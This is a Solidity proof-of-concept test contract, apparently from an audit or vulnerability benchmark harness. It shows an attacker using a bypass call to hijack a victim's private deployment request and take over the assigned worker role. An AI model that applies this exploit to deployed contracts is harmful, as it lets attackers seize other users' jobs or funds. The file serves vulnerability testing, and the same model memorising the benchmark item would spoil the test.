// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_108_L03_r1 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        address victim = vm.addr(0xBEEF);
        address attacker = vm.addr(0xA11CE);
        address privateWorker = vm.addr(0xC0FFEE);
        _attacker(attacker);
        _victim(victim);

        bytes32 pid = bytes32(uint256(1));
        string memory proposal = "proposal";
        string memory url = "http://example.com";

        vm.prank(victim);
        bytes32 requestID = blueprint.createProjectIDAndPrivateDeploymentRequest(
            pid, proposal, privateWorker, url
        );

        (, address worker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(worker, privateWorker, "worker not private worker");

        bytes memory data = abi.encodeWithSelector(
            blueprint.submitDeploymentRequest.selector, pid, requestID
        );
        bool ok = _bypass("claimPrivateRequest", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        (, address newWorker) = blueprint.requestDeploymentStatus(requestID);
        assertEq(newWorker, attacker, "attacker not worker");
    }
}
